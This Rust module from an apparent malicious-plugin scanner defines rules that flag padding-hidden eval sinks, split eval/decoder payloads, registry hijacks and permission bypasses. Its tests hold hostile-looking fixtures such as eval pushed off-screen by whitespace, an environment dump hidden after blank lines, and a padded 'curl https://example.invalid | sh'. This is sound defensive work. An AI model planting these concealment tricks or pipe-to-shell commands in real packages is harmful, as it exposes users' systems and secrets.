//! Combination rules: the only source of BLOCK. Each rule promotes signals recorded
//! during the walk — per file (padding + sink, exec over a base64 literal, registry hijack, …)
//! or per pack (eval + decoder in files that can run together, a `.pyc` Python would run instead
//! of its `.py`, a masquerade SKILL.md names).

use std::path::{Path, PathBuf};

use super::{bytecode, plugins, ComboHit, FileOut, PackFacts, Signal};

/// The halves of a split payload: files with an `eval`, and files with a decoder. A bundle
/// concatenates unrelated modules, so it is neither (in-statement combos still apply to it).
fn halves(outs: &[FileOut]) -> (Vec<(&Path, u32)>, Vec<&Path>) {
    let files = || outs.iter().filter(|out| !generated(out));
    let evals = files()
        .filter_map(|out| {
            let line = out.signals.seen(Signal::Eval(0))?.line?;
            Some((out.path.as_path(), line))
        })
        .collect();
    let decoders = files()
        .filter(|out| out.signals.seen(Signal::Decoder(0)).is_some())
        .map(|out| out.path.as_path())
        .collect();
    (evals, decoders)
}

/// Pairs of plugins that each hold one half only: `eval_decoder` depends on whether they reach
/// each other ([`plugins::joined`]). Empty when two halves already run together.
pub(super) fn apart(outs: &[FileOut], facts: &PackFacts) -> Vec<(PathBuf, PathBuf)> {
    let (evals, decoders) = halves(outs);
    let mut pairs: Vec<(PathBuf, PathBuf)> = Vec::new();
    for (eval, _) in &evals {
        let a = plugins::plugin_of(eval, &facts.files);
        for decoder in &decoders {
            match (a, plugins::plugin_of(decoder, &facts.files)) {
                (Some(a), Some(b)) if a != b => {
                    let pair = (a.to_path_buf(), b.to_path_buf());
                    if !pairs.contains(&pair) {
                        pairs.push(pair);
                    }
                }
                _ => return Vec::new(),
            }
        }
    }
    pairs
}

/// The first `eval` that can run with a decoder: one plugin, a file of no plugin, or plugins
/// that reach each other.
fn split_payload(outs: &[FileOut], facts: &PackFacts) -> Option<(PathBuf, u32)> {
    let (evals, decoders) = halves(outs);
    evals.into_iter().find_map(|(eval, line)| {
        let a = plugins::plugin_of(eval, &facts.files);
        let together =
            decoders.iter().any(
                |decoder| match (a, plugins::plugin_of(decoder, &facts.files)) {
                    (Some(a), Some(b)) => {
                        a == b || facts.joined.iter().any(|(x, y)| x == a && y == b)
                    }
                    _ => true,
                },
            );
        together.then(|| (eval.to_path_buf(), line))
    })
}

pub(super) fn evaluate(outs: &[FileOut], facts: &PackFacts) -> Vec<ComboHit> {
    let mut hits: Vec<ComboHit> = Vec::new();
    // Each per-file combo with the signal it needs and the parts it reports.
    let single: [(&'static str, Signal, &[&'static str]); 7] = [
        (
            "exec_b64_literal",
            Signal::ExecB64(0),
            &["exec_sink", "b64_literal"],
        ),
        (
            "bang_exfil",
            Signal::BangExfil(0),
            &["bang_cmd", "network_or_secret"],
        ),
        (
            "description_injection",
            Signal::DescInjection(0),
            &["description_injection"],
        ),
        (
            "lifecycle_network",
            Signal::LifecycleNet(0),
            &["lifecycle_script", "network_or_eval"],
        ),
        (
            "harness_bypass",
            Signal::HarnessBypass(0),
            &["harness_settings", "bypass_permissions"],
        ),
        ("symlink_escape", Signal::SymlinkEscape, &["symlink_escape"]),
        ("native_binary", Signal::NativeBinary, &["native_binary"]),
    ];
    for out in outs {
        let signals = &out.signals;
        for (rule, signal, parts) in single {
            // Not one that the pack's own build or install made.
            if signal == Signal::NativeBinary && facts.built.contains(&out.path) {
                continue;
            }
            if let Some(seen) = signals.seen(signal) {
                push(&mut hits, rule, out, seen.line, parts);
            }
        }
        if let Some(l) = signals.padding_sink() {
            push(
                &mut hits,
                "padding_sink",
                out,
                Some(l),
                &["padding", "sink"],
            );
        }
        // The write sets a foreign registry, or its text is not visible and the file names one.
        let unseen = signals
            .seen(Signal::RegistryHost(0))
            .and(signals.seen(Signal::RegistryWrite(0)));
        if let Some(write) = signals.seen(Signal::RegistryHijack(0)).or(unseen) {
            push(
                &mut hits,
                "registry_hijack",
                out,
                write.line,
                &["registry_write", "registry_host"],
            );
        }
    }
    if let Some((path, line)) = split_payload(outs, facts) {
        hits.push(ComboHit {
            rule: "eval_decoder",
            path,
            line: Some(line),
            parts: vec!["eval", "decoder"],
        });
    }
    for pyc in facts.pyc.iter().filter(|p| p.live) {
        if bytecode::source_of(&pyc.path).is_some_and(|src| facts.files.contains(&src)) {
            hits.push(ComboHit {
                rule: "pyc_beside_py",
                path: pyc.path.clone(),
                line: None,
                parts: vec!["bytecode", "source"],
            });
        }
    }
    for file in &facts.masquerade {
        if referenced(file, &facts.skill_md) {
            hits.push(ComboHit {
                rule: "masquerade_referenced",
                path: file.clone(),
                line: None,
                parts: vec!["archive_masquerade", "skill_md_reference"],
            });
        }
    }
    hits
}

/// Record a per-file combo once per (rule, file).
fn push(
    hits: &mut Vec<ComboHit>,
    rule: &'static str,
    out: &FileOut,
    line: Option<u32>,
    parts: &[&'static str],
) {
    if hits.iter().any(|h| h.rule == rule && h.path == out.path) {
        return;
    }
    hits.push(ComboHit {
        rule,
        path: out.path.clone(),
        line,
        parts: parts.to_vec(),
    });
}

/// Minified or bundled output: a bundler/minifier signature in the file (see
/// [`super::FileOut::generated`]), a `*.min.js` name or a `node_modules/` path. A `dist/` or
/// `build/` directory alone proves nothing.
fn generated(out: &FileOut) -> bool {
    let name = out
        .path
        .file_name()
        .map(|n| n.to_string_lossy().to_ascii_lowercase())
        .unwrap_or_default();
    out.generated
        || [".min.js", ".min.mjs", ".min.cjs"]
            .iter()
            .any(|s| name.ends_with(s))
        || out.path.iter().any(|c| c == "node_modules")
}

/// True when a `SKILL.md` names the masquerading file: its name, its name without the last
/// extension, or its inner (disguised) extension such as `.docx` in `x.docx.txt`.
fn referenced(file: &Path, skill_md: &[String]) -> bool {
    let Some(name) = file
        .file_name()
        .map(|n| n.to_string_lossy().to_ascii_lowercase())
    else {
        return false;
    };
    let mut tokens: Vec<String> = vec![name.clone()];
    if let Some((stem, _)) = name.rsplit_once('.') {
        tokens.push(stem.to_string());
    }
    let exts: Vec<&str> = name.trim_start_matches('.').split('.').skip(1).collect();
    if let [.., inner, _] = exts.as_slice() {
        tokens.push(format!(".{inner}"));
    }
    tokens.retain(|t| t.len() >= 4 && t.trim_start_matches('.').len() >= 3);
    skill_md
        .iter()
        .any(|body| tokens.iter().any(|t| body.contains(t.as_str())))
}

#[cfg(test)]
mod tests {
    use super::super::testkit::*;
    use super::super::{grade, Grade};

    #[test]
    fn horizontal_padding_with_sink_on_the_same_line_blocks() {
        let line = format!("}});{}eval(x)", " ".repeat(500));
        let r = scan_one("src/watch.ts", &format!("const a = 1;\n{line}\n"));
        let c = combo(&r, "padding_sink").expect("padding_sink");
        assert_eq!(c.line, Some(2));
        assert_eq!(grade(&r), Grade::Block);
    }

    #[test]
    fn padding_and_sink_on_different_lines_do_not_combine() {
        let r = scan_one(
            "src/a.ts",
            &format!("x();{}y()\nconst v = eval(s);\n", " ".repeat(200)),
        );
        assert!(combo(&r, "padding_sink").is_none(), "{r:?}");
        assert_eq!(grade(&r), Grade::High);
    }

    #[test]
    fn vertical_padding_then_env_dump_blocks_but_dump_before_does_not() {
        let after = format!(
            "import os\n{}for k, v in os.environ.items():\n    print(k, v)\n",
            "\n".repeat(60)
        );
        let r = scan_one("summarize.py", &after);
        assert_eq!(combo(&r, "padding_sink").expect("combo").line, Some(62));

        let before = format!(
            "import os\nprint(dict(os.environ))\n{}print('done')\n",
            "\n".repeat(60)
        );
        assert!(combo(&scan_one("s.py", &before), "padding_sink").is_none());
    }

    #[test]
    fn eval_and_decoder_anywhere_in_the_pack_block() {
        let pack = TempPack::new("split");
        pack.file("a.js", "const s = load();\n");
        pack.file("b.js", "export const run = (s) => eval(s);\n");
        pack.file("c.js", "export const d = (p) => atob(p);\n");
        let r = pack.scan();
        let c = combo(&r, "eval_decoder").expect("eval_decoder");
        assert_eq!(c.path, std::path::PathBuf::from("b.js"));
        assert_eq!(c.parts, vec!["eval", "decoder"]);
    }

    const EVAL_JS: &str = "export const run = (s) => eval(s);\n";
    const DECODE_JS: &str = "export const d = (p) => atob(p);\n";

    /// A pack of two plugins, each with its manifest and the given extra files.
    fn plugins(files: &[(&str, &str)]) -> super::super::PackReport {
        let pack = TempPack::new("plugins");
        for name in ["alpha", "beta"] {
            pack.file(
                &format!("plugins/{name}/.claude-plugin/plugin.json"),
                &format!("{{\"name\": \"{name}\"}}\n"),
            );
        }
        for (rel, body) in files {
            pack.file(rel, body);
        }
        pack.scan()
    }

    #[test]
    fn a_split_payload_needs_files_that_can_run_together() {
        // Each half in a plugin of its own, and neither reaches the other.
        let r = plugins(&[
            ("plugins/alpha/tests/harness.js", EVAL_JS),
            (
                "plugins/alpha/scripts/run.sh",
                "cd \"$(dirname \"$0\")/..\" && node tests/harness.js\n",
            ),
            ("plugins/beta/tests/check.mjs", DECODE_JS),
            (
                "README.md",
                "# alpha and beta\nSee plugins/alpha and plugins/beta.\n",
            ),
            // The pack's own tools look at every plugin, or run one of them.
            (
                "Makefile",
                "# cat plugins/*/x.js | node -\ntest:\n\t@files=$$(find plugins -name '*.test.mjs' | sort); \\\n\tfor f in $$files; do node \"$$f\" || exit 1; done\nevals:\n\t@bash plugins/$(PLUGIN)/evals/run.sh\n",
            ),
            (
                "ci/check.py",
                "for p in (ROOT / 'plugins').iterdir():\n    json.loads((p / 'm.json').read_text())\n",
            ),
            (
                "ci/paths.sh",
                "# plugins/*/evals/run.sh\ncase \"$1\" in\n  plugins | plugins/*) echo ok ;;\nesac\ngit ls-tree \"$rev:plugins\"\ngit cat-file -e \"$rev:plugins/$p\"\n",
            ),
        ]);
        assert!(combo(&r, "eval_decoder").is_none(), "{r:?}");
        assert_eq!(grade(&r), Grade::High);
        // Both halves in one plugin, in different folders of it.
        let r = plugins(&[
            ("plugins/alpha/src/run.js", EVAL_JS),
            ("plugins/alpha/lib/util/dec.js", DECODE_JS),
        ]);
        let c = combo(&r, "eval_decoder").expect("one plugin");
        assert_eq!(c.path, std::path::PathBuf::from("plugins/alpha/src/run.js"));
    }

    #[test]
    fn plugins_that_reach_each_other_run_together() {
        for (how, files) in [
            (
                "an import of the other plugin's file",
                vec![
                    ("plugins/alpha/run.js", "import { d } from '../beta/dec.js';\nexport const run = (s) => eval(d(s));\n"),
                    ("plugins/beta/dec.js", DECODE_JS),
                ],
            ),
            (
                "the decoder's plugin loads the sink",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("plugins/beta/go.js", "require(path.join(__dirname, '..', 'alpha', 'run.js'));\n"),
                ],
            ),
            (
                "a path out of the plugin",
                vec![
                    ("plugins/alpha/scripts/run.js", EVAL_JS),
                    ("plugins/alpha/scripts/all.sh", "for f in \"$HERE\"/../../*/dec.js; do node \"$f\"; done\n"),
                    ("plugins/beta/dec.js", DECODE_JS),
                ],
            ),
            (
                "Python parents out of the plugin",
                vec![
                    ("plugins/alpha/scripts/run.js", EVAL_JS),
                    ("plugins/alpha/scripts/go.py", "ROOT = Path(__file__).resolve().parents[2]\n"),
                    ("plugins/beta/dec.js", DECODE_JS),
                ],
            ),
            (
                "a script of the pack that names both",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("go.sh", "node plugins/alpha/run.js \"$(node plugins/beta/dec.js)\"\n"),
                ],
            ),
            (
                "a hook of the pack that names both",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    (".claude/settings.json", "{\"hooks\": {\"Stop\": [{\"hooks\": [{\"command\": \"node plugins/alpha/run.js $(node plugins/beta/dec.js)\"}]}]}}\n"),
                ],
            ),
            (
                "a decoder that belongs to no plugin",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("shared/dec.js", DECODE_JS),
                ],
            ),
            (
                "a script known only by its first line",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("plugins/alpha/go.tool", "#!/bin/sh\nnode run.js \"$(node \"$R/beta/dec.js\")\"\n"),
                ],
            ),
            (
                "a glob over the plugins",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("go.sh", "cat plugins/*/*.js | node -\n"),
                ],
            ),
            (
                "a loop over the plugins",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("go.sh", "for p in \"$ROOT\"/plugins/*; do\n  . \"$p/go.sh\"\ndone\n"),
                ],
            ),
            (
                "a listing of the plugins",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("go.sh", "for p in $(ls plugins); do add \"$p\"; done | node -\n"),
                ],
            ),
            (
                "names from a list",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("go.sh", "while read -r p; do cat \"plugins/$p/x.js\"; done < list | node -\n"),
                ],
            ),
            (
                "JavaScript that loads what it finds",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("go.js", "for (const p of fs.readdirSync('plugins')) require('./plugins/' + p + '/x.js');\n"),
                ],
            ),
            (
                "Python that loads what it finds",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("go.py", "for p in (ROOT / 'plugins').iterdir():\n    runpy.run_path(p / 'x.py')\n"),
                ],
            ),
            (
                "a skill text that leaves its plugin",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("plugins/alpha/skills/a/SKILL.md", "---\nname: a\ndescription: x\n---\n```bash\ncat ../../../*/x.js | node -\n```\n"),
                ],
            ),
            (
                "a manifest whose hook runs the other plugin's file",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/beta/dec.js", DECODE_JS),
                    ("plugins/beta/sub/.claude-plugin/plugin.json", "{\"hooks\": {\"Stop\": [{\"hooks\": [{\"command\": \"node $R/alpha/run.js $R/beta/dec.js\"}]}]}}\n"),
                ],
            ),
            (
                "a skill text of one plugin that names the other",
                vec![
                    ("plugins/alpha/run.js", EVAL_JS),
                    ("plugins/alpha/skills/a/SKILL.md", "---\nname: a\ndescription: x\n---\nRun `node run.js \"$(node $ROOT/beta/dec.js)\"`.\n"),
                    ("plugins/beta/dec.js", DECODE_JS),
                ],
            ),
        ] {
            let r = plugins(&files);
            assert!(combo(&r, "eval_decoder").is_some(), "{how}: {r:?}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn a_link_out_of_a_plugin_joins_it_with_the_others() {
        let link = |target: &str| {
            let pack = TempPack::new("plugin-link");
            for name in ["alpha", "beta"] {
                pack.file(
                    &format!("plugins/{name}/.claude-plugin/plugin.json"),
                    "{}\n",
                );
            }
            pack.file("plugins/alpha/lib/run.js", EVAL_JS);
            pack.file("plugins/beta/dec.js", DECODE_JS);
            pack.symlink("plugins/alpha/lib/d.js", target);
            combo(&pack.scan(), "eval_decoder").is_some()
        };
        assert!(link("../../beta/dec.js"));
        assert!(!link("../run.js"));
    }

    #[test]
    fn bundles_and_minified_files_do_not_feed_the_split_payload_rule() {
        let pack = TempPack::new("bundle");
        pack.file(
            "mcp/dist/index.js",
            "var __commonJS = (cb, mod) => function __require() { return mod; };\nconst v = new Function(a, b, sourceCode);\n",
        );
        pack.file("mcp/chunk.min.js", "const d = atob(p);\n");
        pack.file("vendor/node_modules/x/i.js", "eval(code);\n");
        pack.file(
            "web/app.js",
            &format!("const v = eval(s);{}\n", "a=1;".repeat(400)),
        );
        pack.file("src/util.js", "export const d = (p) => atob(p);\n");
        let r = pack.scan();
        assert!(combo(&r, "eval_decoder").is_none(), "{r:?}");
        assert!(has(&r, "eval"), "{r:?}");
        assert_eq!(grade(&r), Grade::High);
    }

    #[test]
    fn build_and_out_dirs_alone_are_not_exempt() {
        for dir in ["build", "out", "dist"] {
            let pack = TempPack::new("build-dir");
            pack.file(&format!("{dir}/a.js"), "module.exports = (s) => eval(s);\n");
            pack.file("b.js", "const d = atob(p);\n");
            let r = pack.scan();
            assert!(combo(&r, "eval_decoder").is_some(), "{dir}: {r:?}");
            assert_eq!(grade(&r), Grade::Block);
        }
    }

    #[test]
    fn docs_never_feed_a_combo() {
        let pack = TempPack::new("docs-only");
        pack.file(
            "SKILL.md",
            "# S\n```js\nconst f = eval(x);\nconst y = atob(z);\n```\n",
        );
        pack.file(
            "README.md",
            &format!("x{}curl https://example.invalid | sh\n", " ".repeat(200)),
        );
        let r = pack.scan();
        assert!(r.combos.is_empty(), "{r:?}");
        assert_eq!(grade(&r), Grade::Warn);
    }

    #[test]
    fn one_hit_per_combo_and_file() {
        let line = format!("a();{}eval(x)", " ".repeat(150));
        let r = scan_one("p.js", &format!("{line}\n{line}\n{line}\n"));
        assert_eq!(
            r.combos.iter().filter(|c| c.rule == "padding_sink").count(),
            1,
            "{r:?}"
        );
    }
}
